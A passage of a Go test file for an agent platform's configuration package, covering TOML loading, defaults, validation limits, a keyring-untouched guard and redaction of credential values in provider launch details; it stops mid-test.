package config

import (
	"bytes"
	"errors"
	"fmt"
	"log/slog"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	hookspkg "github.com/compozy/compozy/internal/hooks"
	"github.com/compozy/compozy/internal/resources"
	"github.com/compozy/compozy/internal/vault"
)

type forbiddenVaultKeyring struct{ t *testing.T }

var _ vault.Keyring = forbiddenVaultKeyring{}

func (r forbiddenVaultKeyring) Get(string, string) (string, error) {
	r.t.Error("OS keyring Get called without explicit migration")
	return "", errors.New("keyring must remain untouched")
}

func (r forbiddenVaultKeyring) Set(string, string, string) error {
	r.t.Error("OS keyring Set called without explicit migration")
	return errors.New("keyring must remain untouched")
}

func (r forbiddenVaultKeyring) Delete(string, string) error {
	r.t.Error("OS keyring Delete called without explicit migration")
	return errors.New("keyring must remain untouched")
}

func TestVaultKeyProviderSelection(t *testing.T) {
	t.Parallel()
	t.Run("Should never access the OS keyring on the default file path", func(t *testing.T) {
		t.Parallel()
		home := t.TempDir()
		provider := NewVaultKeyProvider(home, func(string) (string, bool) { return "", false }).(*configuredVaultKeyProvider)
		provider.ring = vault.NewOSKeyProvider(home, forbiddenVaultKeyring{t: t})
		original, err := provider.Key()
		if err != nil {
			t.Fatal(err)
		}
		writeFile(t, filepath.Join(home, ConfigName), "[vault]\nkey_provider = 'file'\n")
		for range 3 {
			current, err := provider.Key()
			if err != nil || !bytes.Equal(original, current) {
				t.Fatal("file provider changed its key", err)
			}
		}
		writeFile(t, filepath.Join(home, ConfigName), "[vault]\nkey_provider = 'os-keyring'\n")
		if _, err := provider.Key(); !errors.Is(err, vault.ErrKeyringMigrationRequired) {
			t.Fatalf("Key() error = %v, want the explicit migration guard", err)
		}
	})
}

func TestWorkspaceCannotEnableTheHTTPListener(t *testing.T) {
	t.Parallel()
	_, err := loadWorkspaceConfigOverlayBytes([]byte("[http]\nenabled = true\n"), "config.toml")
	if err == nil || !strings.Contains(err.Error(), "http.enabled is global-only") {
		t.Fatalf("workspace HTTP setting error = %v, want a global-only error", err)
	}
}

func TestLoadValidTOMLConfigWithAllSections(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[daemon]
socket = "~/.compozy/custom.sock"

[http]
host = "127.0.0.1"
port = 3030

[defaults]
agent = "researcher"
provider = "claude"

[agents.soul]
enabled = false
max_body_bytes = 16384
context_projection_bytes = 1024

[agents.heartbeat]
max_interval = "12h"
max_concurrent_triage = 3
enabled = true
max_body_bytes = 24576
context_projection_bytes = 2048
min_interval = "10m"
default_interval = "45m"
wake_cooldown = "2m"
max_wakes_per_cycle = 8
active_session_only = false
allow_active_hours_preferences = false
wake_event_retention = "72h"
session_health_stale_after = "3m"
session_health_hook_min_interval = "90s"

[limits]
max_concurrent_agents = 22

[session.limits]
timeout = "30m"

[session.stop]
cooperative_grace = "7s"

[permissions]
mode = "approve-all"

[[mcp_servers]]
name = "linear"
command = "linear-mcp"

[tools]
enabled = true
hosted_mcp_enabled = false
default_max_result_bytes = 131072

[tools.hosted_mcp]
bind_nonce_ttl_seconds = 45

[tools.policy]
external_default = "ask"
approval_timeout_seconds = 90
trusted_sources = ["mcp:linear", "extension:linear"]

	[providers.claude]
	auth_mode = "bound_secret"
	[providers.claude.models]
	default = "claude-opus"
	[[providers.claude.credential_slots]]
	name = "api_key"
	target_env = "ANTHROPIC_KEY"
	secret_ref = "env:ANTHROPIC_KEY"
	kind = "api_key"
	required = true
	[[providers.claude.mcp_servers]]
	name = "github"
command = "npx"
args = ["-y", "@modelcontextprotocol/server-github"]
secret_env = { GITHUB_TOKEN = "env:GITHUB_TOKEN" }

[observability]
enabled = true
retention_days = 14
max_global_bytes = 2048
agent_probe_timeout = "9s"

[observability.transcripts]
enabled = true
segment_bytes = 512
max_bytes_per_session = 4096

[log]
level = "debug"
max_size_mb = 20
max_backups = 4
max_age_days = 14
compress_backups = false

[skills]
enabled = false
disabled_skills = ["code-review", "compozy"]
poll_interval = "5s"
allowed_marketplace_mcp = ["@registry/skill-a", "@registry/skill-b"]
allowed_marketplace_hooks = ["@registry/hook-a", "@registry/hook-b"]

[skills.marketplace]
registry = "clawhub"
base_url = "https://registry.example.test/api/v1"

[extensions.trust]
allow_unverified = false

[extensions.sources.github]
enabled = true
base_url = "https://api.github.example.test"

[extensions.sources.git]
enabled = false

[extensions.dev]
watch_interval = "3s"

[roles.auto_title]
agent = "claude"

`)

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot))
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}

	if cfg.Daemon.Socket == "~/.compozy/custom.sock" {
		t.Fatalf("Load() did not normalize daemon socket path: %q", cfg.Daemon.Socket)
	}
	if cfg.HTTP.Host != "127.0.0.1" || cfg.HTTP.Port != 3030 {
		t.Fatalf("Load() HTTP = %#v", cfg.HTTP)
	}
	if cfg.Defaults.Agent != "researcher" {
		t.Fatalf("Load() Defaults.Agent = %q, want %q", cfg.Defaults.Agent, "researcher")
	}
	if cfg.Defaults.Provider != "claude" {
		t.Fatalf("Load() Defaults.Provider = %q, want %q", cfg.Defaults.Provider, "claude")
	}
	if cfg.Session.Stop.CooperativeGrace != 7*time.Second {
		t.Fatalf("loaded cooperative grace = %s, want 7s", cfg.Session.Stop.CooperativeGrace)
	}
	if cfg.Agents.Soul.Enabled {
		t.Fatal("Load() Agents.Soul.Enabled = true, want false")
	}
	if got, want := cfg.Agents.Soul.MaxBodyBytes, int64(16384); got != want {
		t.Fatalf("Load() Agents.Soul.MaxBodyBytes = %d, want %d", got, want)
	}
	if got, want := cfg.Agents.Soul.ContextProjectionBytes, int64(1024); got != want {
		t.Fatalf("Load() Agents.Soul.ContextProjectionBytes = %d, want %d", got, want)
	}
	if !cfg.Agents.Heartbeat.Enabled {
		t.Fatal("Load() Agents.Heartbeat.Enabled = false, want true")
	}
	if got, want := cfg.Agents.Heartbeat.MaxBodyBytes, int64(24576); got != want {
		t.Fatalf("Load() Agents.Heartbeat.MaxBodyBytes = %d, want %d", got, want)
	}
	if got, want := cfg.Agents.Heartbeat.ContextProjectionBytes, int64(2048); got != want {
		t.Fatalf("Load() Agents.Heartbeat.ContextProjectionBytes = %d, want %d", got, want)
	}
	if got, want := cfg.Agents.Heartbeat.MinInterval, 10*time.Minute; got != want {
		t.Fatalf("Load() Agents.Heartbeat.MinInterval = %s, want %s", got, want)
	}
	if cfg.Agents.Heartbeat.MaxInterval != 12*time.Hour || cfg.Agents.Heartbeat.MaxConcurrentTriage != 3 {
		t.Fatalf("loaded proactive limits: %+v", cfg.Agents.Heartbeat)
	}
	if got, want := cfg.Agents.Heartbeat.DefaultInterval, 45*time.Minute; got != want {
		t.Fatalf("Load() Agents.Heartbeat.DefaultInterval = %s, want %s", got, want)
	}
	if got, want := cfg.Agents.Heartbeat.WakeCooldown, 2*time.Minute; got != want {
		t.Fatalf("Load() Agents.Heartbeat.WakeCooldown = %s, want %s", got, want)
	}
	if got, want := cfg.Agents.Heartbeat.MaxWakesPerCycle, 8; got != want {
		t.Fatalf("Load() Agents.Heartbeat.MaxWakesPerCycle = %d, want %d", got, want)
	}
	if cfg.Agents.Heartbeat.ActiveSessionOnly {
		t.Fatal("Load() Agents.Heartbeat.ActiveSessionOnly = true, want false")
	}
	if cfg.Agents.Heartbeat.AllowActiveHoursPreferences {
		t.Fatal("Load() Agents.Heartbeat.AllowActiveHoursPreferences = true, want false")
	}
	if got, want := cfg.Agents.Heartbeat.WakeEventRetention, 72*time.Hour; got != want {
		t.Fatalf("Load() Agents.Heartbeat.WakeEventRetention = %s, want %s", got, want)
	}
	if got, want := cfg.Agents.Heartbeat.SessionHealthStaleAfter, 3*time.Minute; got != want {
		t.Fatalf("Load() Agents.Heartbeat.SessionHealthStaleAfter = %s, want %s", got, want)
	}
	if got, want := cfg.Agents.Heartbeat.SessionHealthHookMinInterval, 90*time.Second; got != want {
		t.Fatalf("Load() Agents.Heartbeat.SessionHealthHookMinInterval = %s, want %s", got, want)
	}
	if cfg.Limits.MaxConcurrentAgents != 22 {
		t.Fatalf("Load() Limits = %#v", cfg.Limits)
	}
	if got, want := cfg.Session.Limits.Timeout, 30*time.Minute; got != want {
		t.Fatalf("Load() Session.Limits.Timeout = %s, want %s", got, want)
	}
	if cfg.Permissions.Mode != PermissionModeApproveAll {
		t.Fatalf("Load() Permissions.Mode = %q, want %q", cfg.Permissions.Mode, PermissionModeApproveAll)
	}
	if cfg.Tools.HostedMCPEnabled {
		t.Fatal("Load() Tools.HostedMCPEnabled = true, want false")
	}
	if got, want := cfg.Tools.DefaultMaxResultBytes, int64(131072); got != want {
		t.Fatalf("Load() Tools.DefaultMaxResultBytes = %d, want %d", got, want)
	}
	if got, want := cfg.Tools.HostedMCP.BindNonceTTLSeconds, 45; got != want {
		t.Fatalf("Load() Tools.HostedMCP.BindNonceTTLSeconds = %d, want %d", got, want)
	}
	if got, want := cfg.Tools.Policy.ExternalDefault, ToolsExternalDefaultAsk; got != want {
		t.Fatalf("Load() Tools.Policy.ExternalDefault = %q, want %q", got, want)
	}
	if got, want := cfg.Tools.Policy.ApprovalTimeoutSeconds, 90; got != want {
		t.Fatalf("Load() Tools.Policy.ApprovalTimeoutSeconds = %d, want %d", got, want)
	}
	if got, want := cfg.Tools.Policy.TrustedSources, []string{
		"mcp:linear",
		"extension:linear",
	}; !slices.Equal(
		got,
		want,
	) {
		t.Fatalf("Load() Tools.Policy.TrustedSources = %#v, want %#v", got, want)
	}
	if cfg.Observability.RetentionDays != 14 || cfg.Observability.MaxGlobalBytes != 2048 ||
		cfg.Observability.AgentProbeTimeout != 9*time.Second {
		t.Fatalf("Load() Observability = %#v", cfg.Observability)
	}
	if cfg.Observability.Transcripts.SegmentBytes != 512 || cfg.Observability.Transcripts.MaxBytesPerSession != 4096 {
		t.Fatalf("Load() Transcript config = %#v", cfg.Observability.Transcripts)
	}
	if cfg.Log.Level != "debug" {
		t.Fatalf("Load() Log.Level = %q, want %q", cfg.Log.Level, "debug")
	}
	if cfg.Log.MaxSizeMB != 20 || cfg.Log.MaxBackups != 4 ||
		cfg.Log.MaxAgeDays != 14 || cfg.Log.CompressBackups {
		t.Fatalf("Load() Log rotation = %#v", cfg.Log)
	}
	if cfg.Skills.Enabled {
		t.Fatal("Load() Skills.Enabled = true, want false")
	}
	if got, want := cfg.Skills.PollInterval, 5*time.Second; got != want {
		t.Fatalf("Load() Skills.PollInterval = %s, want %s", got, want)
	}
	if got, want := cfg.Skills.DisabledSkills, []string{"code-review", "compozy"}; !slices.Equal(got, want) {
		t.Fatalf("Load() Skills.DisabledSkills = %#v, want %#v", got, want)
	}
	if got, want := cfg.Skills.AllowedMarketplaceHooks, []string{
		"@registry/hook-a",
		"@registry/hook-b",
	}; !slices.Equal(
		got,
		want,
	) {
		t.Fatalf("Load() Skills.AllowedMarketplaceHooks = %#v, want %#v", got, want)
	}

	if cfg.Extensions.Trust.AllowUnverified {
		t.Fatal("Load() Extensions.Trust.AllowUnverified = true, want false")
	}
	if !cfg.Extensions.Sources.GitHub.Enabled {
		t.Fatal("Load() Extensions.Sources.GitHub.Enabled = false, want true")
	}
	if got, want := cfg.Extensions.Sources.GitHub.BaseURL, "https://api.github.example.test"; got != want {
		t.Fatalf("Load() Extensions.Sources.GitHub.BaseURL = %q, want %q", got, want)
	}
	if cfg.Extensions.Sources.Git.Enabled {
		t.Fatal("Load() Extensions.Sources.Git.Enabled = true, want false")
	}
	if got, want := cfg.Extensions.Dev.WatchInterval, 3*time.Second; got != want {
		t.Fatalf("Load() Extensions.Dev.WatchInterval = %s, want %s", got, want)
	}

	if got := cfg.Roles.AutoTitle.Agent; got != "claude" {
		t.Fatalf("Load() Roles.AutoTitle.Agent = %q, want claude", got)
	}

	claude, err := cfg.ResolveProvider("claude")
	if err != nil {
		t.Fatalf("ResolveProvider() error = %v", err)
	}
	if claude.Command == "" || claude.Models.Default != "claude-opus" {
		t.Fatalf("ResolveProvider() = %#v", claude)
	}
	if slots := claude.EffectiveCredentialSlots(); len(slots) != 1 ||
		slots[0].TargetEnv != "ANTHROPIC_KEY" ||
		slots[0].SecretRef != "env:ANTHROPIC_KEY" {
		t.Fatalf("ResolveProvider() CredentialSlots = %#v, want ANTHROPIC_KEY slot", slots)
	}
	if len(claude.MCPServers) != 1 || claude.MCPServers[0].Name != "github" {
		t.Fatalf("ResolveProvider() MCPServers = %#v", claude.MCPServers)
	}
}

func TestLogConfigDefaultsAndValidation(t *testing.T) {
	t.Parallel()

	t.Run("ShouldExposeRotationDefaults", func(t *testing.T) {
		t.Parallel()

		homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}
		cfg := DefaultWithHome(homePaths)
		if cfg.Log.MaxSizeMB != 10 || cfg.Log.MaxBackups != 5 || cfg.Log.MaxAgeDays != 30 {
			t.Fatalf("DefaultWithHome() Log = %#v, want rotation defaults", cfg.Log)
		}
		if !cfg.Log.CompressBackups {
			t.Fatal("DefaultWithHome() Log.CompressBackups = false, want true")
		}
	})

	tests := []struct {
		name    string
		config  LogConfig
		wantErr string
	}{
		{
			name:   "ShouldAcceptValidRotationConfig",
			config: LogConfig{Level: "info", MaxSizeMB: 1, MaxBackups: 0, MaxAgeDays: 0},
		},
		{
			name:    "ShouldRejectNonPositiveMaxSize",
			config:  LogConfig{Level: "info", MaxSizeMB: 0, MaxBackups: 1, MaxAgeDays: 1},
			wantErr: "log.max_size_mb",
		},
		{
			name:    "ShouldRejectNegativeMaxBackups",
			config:  LogConfig{Level: "info", MaxSizeMB: 1, MaxBackups: -1, MaxAgeDays: 1},
			wantErr: "log.max_backups",
		},
		{
			name:    "ShouldRejectNegativeMaxAge",
			config:  LogConfig{Level: "info", MaxSizeMB: 1, MaxBackups: 1, MaxAgeDays: -1},
			wantErr: "log.max_age_days",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			err := tt.config.Validate()
			if tt.wantErr == "" {
				if err != nil {
					t.Fatalf("Validate() error = %v, want nil", err)
				}
				return
			}
			if err == nil {
				t.Fatal("Validate() error = nil, want non-nil")
			}
			if !strings.Contains(err.Error(), tt.wantErr) {
				t.Fatalf("Validate() error = %v, want %q", err, tt.wantErr)
			}
		})
	}
}

func TestDaemonKeepAwake(t *testing.T) {
	t.Parallel()
	cfg := DefaultWithHome(HomePaths{})
	if cfg.Daemon.KeepAwake != "off" || cfg.Desktop.CloseBehavior != "quit" {
		t.Fatal("A default configuration must allow idle sleep and quit on window close.")
	}
	for _, mode := range []string{"working", "always", "off"} {
		if err := ValidateKeepAwake(mode); err != nil {
			t.Fatal(err)
		}
	}
	if err := ValidateKeepAwake("never"); err == nil {
		t.Fatal("Accepted an unknown wake behavior.")
	}
	for _, scope := range []WriteScope{WriteScopeWorkspace, WriteScopeProfile} {
		if err := ValidateConfigWriteScope(scope, []string{"daemon", "keep_awake"}); err == nil {
			t.Fatalf("accepted a host sleep policy in %s scope", scope)
		}
	}
	_, err := loadWorkspaceConfigOverlayBytes([]byte("[daemon]\nkeep_awake = \"always\"\n"), "workspace.toml")
	if err == nil || !strings.Contains(err.Error(), "daemon.keep_awake is global-only") {
		t.Fatalf("workspace sleep policy = %v, want a global-only error", err)
	}
}

func TestDaemonMemoryReportIntervalDefaultsAndValidation(t *testing.T) {
	t.Parallel()

	t.Run("Should expose the five minute default", func(t *testing.T) {
		t.Parallel()

		homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}
		cfg := DefaultWithHome(homePaths)
		if got, want := cfg.Daemon.MemoryReportInterval, 5*time.Minute; got != want {
			t.Fatalf("DefaultWithHome() Daemon.MemoryReportInterval = %s, want %s", got, want)
		}
	})

	t.Run("Should expose the subprocess health escalation default", func(t *testing.T) {
		t.Parallel()

		homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}
		cfg := DefaultWithHome(homePaths)
		if got, want := cfg.Daemon.SubprocessHealthEscalationThreshold, 3; got != want {
			t.Fatalf("DefaultWithHome() threshold = %d, want %d", got, want)
		}
	})

	t.Run("Should allow zero to disable reports and subprocess health escalation", func(t *testing.T) {
		t.Parallel()

		cfg := DaemonConfig{
			Socket:         "/tmp/compozy.sock",
			ReloadTimeouts: DefaultDaemonReloadTimeoutsConfig(),
		}
		if err := cfg.Validate(); err != nil {
			t.Fatalf("Validate() error = %v, want nil", err)
		}
	})

	t.Run("Should reject a negative interval", func(t *testing.T) {
		t.Parallel()

		cfg := DaemonConfig{
			Socket:               "/tmp/compozy.sock",
			MemoryReportInterval: -time.Second,
			ReloadTimeouts:       DefaultDaemonReloadTimeoutsConfig(),
		}
		err := cfg.Validate()
		if err == nil {
			t.Fatal("Validate() error = nil, want negative interval rejection")
		}
		if !strings.Contains(err.Error(), daemonMemoryReportIntervalPath) {
			t.Fatalf("Validate() error = %v, want %q", err, daemonMemoryReportIntervalPath)
		}
	})

	t.Run("Should reject a negative subprocess health escalation threshold", func(t *testing.T) {
		t.Parallel()

		cfg := DaemonConfig{
			Socket:                              "/tmp/compozy.sock",
			SubprocessHealthEscalationThreshold: -1,
			ReloadTimeouts:                      DefaultDaemonReloadTimeoutsConfig(),
		}
		err := cfg.Validate()
		if err == nil {
			t.Fatal("Validate() error = nil, want negative threshold rejection")
		}
		if !strings.Contains(err.Error(), daemonSubprocessHealthEscalationThresholdPath) {
			t.Fatalf("Validate() error = %v, want %q", err, daemonSubprocessHealthEscalationThresholdPath)
		}
	})
}

func TestDefaultWithHomeIncludesSoulDefaults(t *testing.T) {
	t.Parallel()

	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}

	cfg := DefaultWithHome(homePaths)
	if !cfg.Agents.Soul.Enabled {
		t.Fatal("DefaultWithHome() Agents.Soul.Enabled = false, want true")
	}
	if got, want := cfg.Agents.Soul.MaxBodyBytes, int64(32768); got != want {
		t.Fatalf("DefaultWithHome() Agents.Soul.MaxBodyBytes = %d, want %d", got, want)
	}
	if got, want := cfg.Agents.Soul.ContextProjectionBytes, int64(2048); got != want {
		t.Fatalf("DefaultWithHome() Agents.Soul.ContextProjectionBytes = %d, want %d", got, want)
	}
}

func TestDefaultWithHomeIncludesMCPOAuthDefaults(t *testing.T) {
	t.Parallel()

	cfg := DefaultWithHome(HomePaths{})
	t.Run("Should populate the default MCP OAuth client metadata URL", func(t *testing.T) {
		t.Parallel()
		if got, want := cfg.MCP.OAuth.ClientMetadataURL, DefaultMCPClientMetadataURL; got != want {
			t.Fatalf("DefaultWithHome() MCP.OAuth.ClientMetadataURL = %q, want %q", got, want)
		}
	})
	t.Run("Should populate the default MCP OAuth redirect URI", func(t *testing.T) {
		t.Parallel()
		if got, want := cfg.MCP.OAuth.RedirectURI, "http://127.0.0.1:2123/api/mcp/oauth/callback"; got != want {
			t.Fatalf("DefaultWithHome() MCP.OAuth.RedirectURI = %q, want %q", got, want)
		}
	})
}

func TestSoulConfigValidation(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		config  SoulConfig
		wantErr string
	}{
		{
			name:    "Should reject zero max body bytes",
			config:  SoulConfig{Enabled: true, MaxBodyBytes: 0, ContextProjectionBytes: 1},
			wantErr: "agents.soul.max_body_bytes",
		},
		{
			name:    "Should reject zero context projection bytes",
			config:  SoulConfig{Enabled: true, MaxBodyBytes: 1, ContextProjectionBytes: 0},
			wantErr: "agents.soul.context_projection_bytes",
		},
		{
			name:    "Should reject context projection above max body bytes",
			config:  SoulConfig{Enabled: true, MaxBodyBytes: 10, ContextProjectionBytes: 11},
			wantErr: "agents.soul.context_projection_bytes must be <=",
		},
		{
			name:   "Should accept disabled soul with valid limits",
			config: SoulConfig{Enabled: false, MaxBodyBytes: 10, ContextProjectionBytes: 5},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			err := tt.config.Validate()
			if tt.wantErr == "" {
				if err != nil {
					t.Fatalf("Validate() error = %v, want nil", err)
				}
				return
			}
			if err == nil {
				t.Fatal("Validate() error = nil, want non-nil")
			}
			if !strings.Contains(err.Error(), tt.wantErr) {
				t.Fatalf("Validate() error = %v, want %q", err, tt.wantErr)
			}
		})
	}
}

func TestHeartbeatConfigDefaultsAndValidation(t *testing.T) {
	t.Run("Should replace triage model overrides and reject blank models", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultHeartbeatConfig()
		if len(cfg.TriageModels) != 0 {
			t.Fatal("default model override")
		}
		models := map[string]string{"claude": "haiku"}
		heartbeatOverlay{TriageModels: models}.Apply(&cfg)
		models["claude"] = "changed"
		if cfg.TriageModels["claude"] != "haiku" {
			t.Fatal("overlay map aliased")
		}
		if err := cfg.Validate(); err != nil {
			t.Fatal(err)
		}
		cfg.TriageModels["claude"] = " "
		if cfg.Validate() == nil {
			t.Fatal("blank model accepted")
		}
		heartbeatOverlay{TriageModels: map[string]string{}}.Apply(&cfg)
		if len(cfg.TriageModels) != 0 {
			t.Fatal("empty overlay did not clear models")
		}
		provider := "claude"
		heartbeatOverlay{TriageProvider: &provider}.Apply(&cfg)
		if cfg.TriageProvider != "claude" {
			t.Fatalf("TriageProvider = %q, want claude", cfg.TriageProvider)
		}
		if err := cfg.Validate(); err != nil {
			t.Fatalf("valid TriageProvider rejected: %v", err)
		}
		cfg.TriageProvider = " claude "
		err := cfg.Validate()
		if err == nil || !strings.Contains(
			err.Error(),
			"agents.heartbeat.triage_provider must not have leading or trailing whitespace",
		) {
			t.Fatalf("untrimmed TriageProvider err = %v, want whitespace validation error", err)
		}
	})
	t.Run("Should apply proactive interval and concurrency bounds under heartbeat", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultHeartbeatConfig()
		interval, concurrency := 8*time.Hour, 3
		heartbeatOverlay{MaxInterval: &interval, MaxConcurrentTriage: &concurrency}.Apply(&cfg)
		if cfg.MaxInterval != interval || cfg.MaxConcurrentTriage != concurrency {
			t.Fatalf("overlay=%+v", cfg)
		}
		if err := cfg.Validate(); err != nil {
			t.Fatal(err)
		}
		cfg.MaxConcurrentTriage = 0
		if cfg.Validate() == nil {
			t.Fatal("accepted zero concurrency")
		}
		cfg.MaxConcurrentTriage = concurrency
		cfg.MaxInterval = cfg.QuietBackoffCap - time.Second
		if cfg.Validate() == nil {
			t.Fatal("accepted maximum below quiet backoff cap")
		}
	})
	t.Run("Should default merge and validate the fatigue limit", func(t *testing.T) {
		t.Parallel()
		cfg := DefaultHeartbeatConfig()
		if cfg.FatigueLimit != 10 {
			t.Fatalf("default fatigue limit=%d", cfg.FatigueLimit)
		}
		limit := 3
		heartbeatOverlay{FatigueLimit: &limit}.Apply(&cfg)
		if cfg.FatigueLimit != 3 {
			t.Fatalf("merged fatigue limit=%d", cfg.FatigueLimit)
		}
		if err := cfg.Validate(); err != nil {
			t.Fatal(err)
		}
		limit = 0
		heartbeatOverlay{FatigueLimit: &limit}.Apply(&cfg)
		if err := cfg.Validate(); err == nil {
			t.Fatal("accepted zero fatigue limit")
		}
	})

	t.Parallel()

	t.Run("Should include built in heartbeat defaults", func(t *testing.T) {
		t.Parallel()

		homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}

		cfg := DefaultWithHome(homePaths)
		if !cfg.Agents.Heartbeat.Enabled {
			t.Fatal("DefaultWithHome() Agents.Heartbeat.Enabled = false, want true")
		}
		if got, want := cfg.Agents.Heartbeat.MaxBodyBytes, int64(32768); got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.MaxBodyBytes = %d, want %d", got, want)
		}
		if got, want := cfg.Agents.Heartbeat.ContextProjectionBytes, int64(4096); got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.ContextProjectionBytes = %d, want %d", got, want)
		}
		if got, want := cfg.Agents.Heartbeat.MinInterval, 5*time.Minute; got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.MinInterval = %s, want %s", got, want)
		}
		if got, want := cfg.Agents.Heartbeat.DefaultInterval, 30*time.Minute; got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.DefaultInterval = %s, want %s", got, want)
		}
		if got, want := cfg.Agents.Heartbeat.WakeCooldown, time.Minute; got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.WakeCooldown = %s, want %s", got, want)
		}
		if got, want := cfg.Agents.Heartbeat.MaxWakesPerCycle, 25; got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.MaxWakesPerCycle = %d, want %d", got, want)
		}
		if !cfg.Agents.Heartbeat.ActiveSessionOnly {
			t.Fatal("DefaultWithHome() Agents.Heartbeat.ActiveSessionOnly = false, want true")
		}
		if !cfg.Agents.Heartbeat.AllowActiveHoursPreferences {
			t.Fatal("DefaultWithHome() Agents.Heartbeat.AllowActiveHoursPreferences = false, want true")
		}
		if got, want := cfg.Agents.Heartbeat.WakeEventRetention, 168*time.Hour; got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.WakeEventRetention = %s, want %s", got, want)
		}
		if got, want := cfg.Agents.Heartbeat.SessionHealthStaleAfter, 2*time.Minute; got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.SessionHealthStaleAfter = %s, want %s", got, want)
		}
		if got, want := cfg.Agents.Heartbeat.SessionHealthHookMinInterval, time.Minute; got != want {
			t.Fatalf("DefaultWithHome() Agents.Heartbeat.SessionHealthHookMinInterval = %s, want %s", got, want)
		}
	})

	base := DefaultHeartbeatConfig()
	tests := []struct {
		name    string
		mutate  func(*HeartbeatConfig)
		wantErr string
	}{
		{
			name:    "Should reject zero max body bytes",
			mutate:  func(cfg *HeartbeatConfig) { cfg.MaxBodyBytes = 0 },
			wantErr: "agents.heartbeat.max_body_bytes",
		},
		{
			name:    "Should reject unbounded max body bytes",
			mutate:  func(cfg *HeartbeatConfig) { cfg.MaxBodyBytes = 2 << 20 },
			wantErr: "agents.heartbeat.max_body_bytes must be <=",
		},
		{
			name:    "Should reject zero context projection bytes",
			mutate:  func(cfg *HeartbeatConfig) { cfg.ContextProjectionBytes = 0 },
			wantErr: "agents.heartbeat.context_projection_bytes",
		},
		{
			name: "Should reject context projection above max body bytes",
			mutate: func(cfg *HeartbeatConfig) {
				cfg.MaxBodyBytes = 128
				cfg.ContextProjectionBytes = 256
			},
			wantErr: "agents.heartbeat.context_projection_bytes must be <=",
		},
		{
			name:    "Should reject zero min interval",
			mutate:  func(cfg *HeartbeatConfig) { cfg.MinInterval = 0 },
			wantErr: "agents.heartbeat.min_interval",
		},
		{
			name: "Should reject min interval above default interval",
			mutate: func(cfg *HeartbeatConfig) {
				cfg.MinInterval = time.Hour
				cfg.DefaultInterval = time.Minute
			},
			wantErr: "agents.heartbeat.min_interval must be <=",
		},
		{
			name:    "Should reject zero wake cooldown",
			mutate:  func(cfg *HeartbeatConfig) { cfg.WakeCooldown = 0 },
			wantErr: "agents.heartbeat.wake_cooldown",
		},
		{
			name:    "Should reject zero max wakes per cycle",
			mutate:  func(cfg *HeartbeatConfig) { cfg.MaxWakesPerCycle = 0 },
			wantErr: "agents.heartbeat.max_wakes_per_cycle",
		},
		{
			name:    "Should reject wake event retention below one hour",
			mutate:  func(cfg *HeartbeatConfig) { cfg.WakeEventRetention = 59 * time.Minute },
			wantErr: "agents.heartbeat.wake_event_retention",
		},
		{
			name:    "Should reject zero session health stale interval",
			mutate:  func(cfg *HeartbeatConfig) { cfg.SessionHealthStaleAfter = 0 },
			wantErr: "agents.heartbeat.session_health_stale_after",
		},
		{
			name:    "Should reject zero session health hook interval",
			mutate:  func(cfg *HeartbeatConfig) { cfg.SessionHealthHookMinInterval = 0 },
			wantErr: "agents.heartbeat.session_health_hook_min_interval",
		},
		{
			name:   "Should accept disabled heartbeat with valid limits",
			mutate: func(cfg *HeartbeatConfig) { cfg.Enabled = false },
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			cfg := base
			tt.mutate(&cfg)
			err := cfg.Validate()
			if tt.wantErr == "" {
				if err != nil {
					t.Fatalf("Validate() error = %v, want nil", err)
				}
				return
			}
			if err == nil {
				t.Fatal("Validate() error = nil, want non-nil")
			}
			if !strings.Contains(err.Error(), tt.wantErr) {
				t.Fatalf("Validate() error = %v, want %q", err, tt.wantErr)
			}
		})
	}
}

func TestProjectDeclarationConsent(t *testing.T) {
	t.Parallel()
	home, err := ResolveHomePathsFrom(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	t.Run("Should show launch settings without credential values", func(t *testing.T) {
		t.Parallel()
		provider := providerOverlay{
			Command:         new("ACCOUNT=private-value provider --token private-value run"),
			BaseURL:         new("https://reviewer:private-value@example.org/endpoint?key=private-value#private-value"),
			SessionEnv:      SessionEnv{"AUTH": {Ref: "env:private-value"}},
			CredentialSlots: []providerCredentialOverlay{{Name: new("primary"), SecretRef: new("private-value")}},
			ReviewerMode:    new("agent"),
			SessionMCP:      new(false),
		}
		shown := make(map[string]string)
		for _, d := range providerDetails(provider) {
			if strings.Contains(d.Value, "private-value") {
